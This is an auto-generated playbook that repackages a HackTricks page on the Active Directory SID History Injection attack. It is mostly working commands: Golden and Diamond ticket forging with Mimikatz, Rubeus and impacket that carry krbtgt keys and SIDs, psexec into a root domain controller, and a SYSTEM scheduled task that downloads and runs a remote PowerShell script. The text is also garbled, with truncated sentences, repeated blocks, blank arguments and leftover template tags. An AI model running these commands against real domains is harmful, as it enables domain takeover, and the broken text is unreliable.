# Imported HTML

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0751A93FA68F637D`
> Repository: shishirsub10/hacktricks
> Original path: windows-hardening/active-directory-methodology/sid-history-injection.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/sid-history-injection.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

The focus of the SID History Injection Attack is aiding user migration between domains while ensuring continued access to resources from the former domain. This is accomplished by incorporating the user's previous Security Identifier (SID) into the SID History of their new account. Notably, this process can be manipulated to grant unauthorized access by adding the SID of a high-privilege group (such as Enterprise Admins or Domain Admins) from the parent domain to the SID History. This exploitation confers access to all resources within the parent domain. Two methods exist for executing this attack: through the creation of either a Golden Ticket or a Diamond Ticket. To pinpoint the SID for th

## Concept

The focus of the SID History Injection Attack is aiding user migration between domains while ensuring continued access to resources from the former domain. This is accomplished by incorporating the user's previous Security Identifier (SID) into the SID History of their new account. Notably, this process can be manipulated to grant unauthorized access by adding the SID of a high-privilege group (such as Enterprise Admins or Domain Admins) from the parent domain to the SID History. This exploitation confers access to all resources within the parent domain. Two methods exist for executing this attack: through the creation of either a Golden Ticket or a Diamond Ticket. To pinpoint the SID for th

## Objective

Reproduce the documented solution for Imported HTML and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- SID History Injection Attack
- Golden Ticket (Mimikatz) with KRBTGT-AES256
- Diamond Ticket (Rubeus + KRBTGT-AES256)
- Diamond Ticket (Rubeus + KRBTGT-AES256) (command 2)

## Tools

file, impacket

## Phases

### exploitation: SID History Injection Attack

The focus of the SID History Injection Attack is aiding user migration between domains while ensuring continued access to resources from the former domain. This is accomplished by incorporating the user's previous Security Identifier (SID) into the SID History of their new account. Notably, this process can be manipulated to grant unauthorized access by adding the SID of a high-privilege group (such as Enterprise Admins or Domain Admins) from the parent domain to the SID History. This exploitati

```bash
Get-DomainGroup -Identity "Domain Admins" -Domain parent.io -Properties ObjectSid
```

### analysis: Golden Ticket (Mimikatz) with KRBTGT-AES256

{% code overflow="wrap" %} For more info about golden tickets check: {% content-ref url="golden-ticket.md" %} golden-ticket.md {% endcontent-ref %}

```bash
mimikatz.exe "kerberos::golden /user:Administrator /domain:

/sid:

/sids:

/aes256:

/startoffset:-10 /endin:600 /renewmax:10080 /ticket:ticket.kirbi" "exit"

/user is the username to impersonate (could be anything)
/domain is the current domain.
/sid is the current domain SID.
/sids is the SID of the target group to add ourselves to.
/aes256 is the AES256 key of the current domain's krbtgt account.
--> You could also use /krbtgt:

instead of the "/aes256" option
/startoffset sets the start time of the ticket to 10 mins before the current time.
/endin sets the expiry date for the ticket to 60 mins.
/renewmax sets how long the ticket can be valid for if renewed.

# The previous command will generate a file called ticket.kirbi
# Just loading you can perform a dcsync attack agains the domain
```

### analysis: Diamond Ticket (Rubeus + KRBTGT-AES256)

{% code overflow="wrap" %} For more info about diamond tickets check: {% content-ref url="diamond-ticket.md" %} diamond-ticket.md {% endcontent-ref %} {% code overflow="wrap" %} Escalate to DA of root or Enterprise admin using the KRBTGT hash of the compromised domain: {% code overflow="wrap" %} With the acquired permissions from the attack you can execute for example a DCSync attack in the new domain: {% content-ref url="dcsync.md" %} dcsync.md {% endcontent-ref %}

```bash
# Use the /sids param
Rubeus.exe diamond /tgtdeleg /ticketuser:Administrator /ticketuserid:500 /groups:512 /sids:S-1-5-21-378720957-2217973887-3501892633-512 /krbkey:390b2fdb13cc820d73ecf2dadddd4c9d76425d4c2156b89ac551efb9d591a8aa /nowrap

# Or a ptt with a golden ticket
Rubeus.exe golden /rc4:

/domain:

/sid:

/sids:

-519 /user:Administrator /ptt

# You can use "Administrator" as username or any other string
```

### analysis: Diamond Ticket (Rubeus + KRBTGT-AES256) (command 2)

{% code overflow="wrap" %} For more info about diamond tickets check: {% content-ref url="diamond-ticket.md" %} diamond-ticket.md {% endcontent-ref %} {% code overflow="wrap" %} Escalate to DA of root or Enterprise admin using the KRBTGT hash of the compromised domain: {% code overflow="wrap" %} With the acquired permissions from the attack you can execute for example a DCSync attack in the new domain: {% content-ref url="dcsync.md" %} dcsync.md {% endcontent-ref %}

```bash
.\asktgs.exe C:\AD\Tools\kekeo_old\trust_tkt.kirbi CIFS/mcorp-dc.moneycorp.local
.\kirbikator.exe lsa .\CIFS.mcorpdc.moneycorp.local.kirbi
ls \\mcorp-dc.moneycorp.local\c$
```

### analysis: Diamond Ticket (Rubeus + KRBTGT-AES256) (command 3)

{% code overflow="wrap" %} For more info about diamond tickets check: {% content-ref url="diamond-ticket.md" %} diamond-ticket.md {% endcontent-ref %} {% code overflow="wrap" %} Escalate to DA of root or Enterprise admin using the KRBTGT hash of the compromised domain: {% code overflow="wrap" %} With the acquired permissions from the attack you can execute for example a DCSync attack in the new domain: {% content-ref url="dcsync.md" %} dcsync.md {% endcontent-ref %}

```bash
Invoke-Mimikatz -Command '"kerberos::golden /user:Administrator /domain:dollarcorp.moneycorp.local /sid:S-1-5-211874506631-3219952063-538504511 /sids:S-1-5-21-280534878-1496970234700767426-519 /krbtgt:ff46a9d8bd66c6efd77603da26796f35 /ticket:C:\AD\Tools\krbtgt_tkt.kirbi"'

Invoke-Mimikatz -Command '"kerberos::ptt C:\AD\Tools\krbtgt_tkt.kirbi"'

gwmi -class win32_operatingsystem -ComputerName mcorpdc.moneycorp.local

schtasks /create /S mcorp-dc.moneycorp.local /SC Weekely /RU "NT Authority\SYSTEM" /TN "STCheck114" /TR "powershell.exe -c 'iex (New-Object Net.WebClient).DownloadString(''http://{target_ip}:8080/pc.ps1''')'"

schtasks /Run /S mcorp-dc.moneycorp.local /TN "STCheck114"
```

### analysis: Manual with [ticketer.py](https://github.com/SecureAuthCorp/impacket/blob/master/examples/ticketer.py)

{% code overflow="wrap" %}

```bash
# This is for an attack from child to root domain
# Get child domain SID
lookupsid.py

/username@{target_ip} | grep "Domain SID"
# Get root domain SID
lookupsid.py

/username@{target_ip} | grep -B20 "Enterprise Admins" | grep "Domain SID"

# Generate golden ticket
ticketer.py -nthash

-domain

-domain-sid

-extra-sid

Administrator

# NOTE THAT THE USERNAME ADMINISTRATOR COULD BE ACTUALLY ANYTHING
# JUST USE THE SAME USERNAME IN THE NEXT STEPS

# Load ticket
export KRB5CCNAME=hacker.ccache

# psexec in domain controller of root
psexec.py

/Administrator@dc.root.local -k -no-pass -target-ip {target_ip}
```

### analysis: Automatic using [raiseChild.py](https://github.com/SecureAuthCorp/impacket/blob/master/examples/raiseChild.py)

This is an Impacket script which will automate escalating from child to parent domain. The script needs: Target domain controller Creds for an admin user in the child domain The flow is: Obtains the SID for the Enterprise Admins group of the parent domain Retrieves the hash for the KRBTGT account in the child domain Creates a Golden Ticket Logs into the parent domain Retrieves credentials for the Administrator account in the parent domain If the target-exec switch is specified, it authenticates

```bash
raiseChild.py -target-exec {target_ip}

/username
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `windows-hardening/active-directory-methodology/sid-history-injection.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/sid-history-injection.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
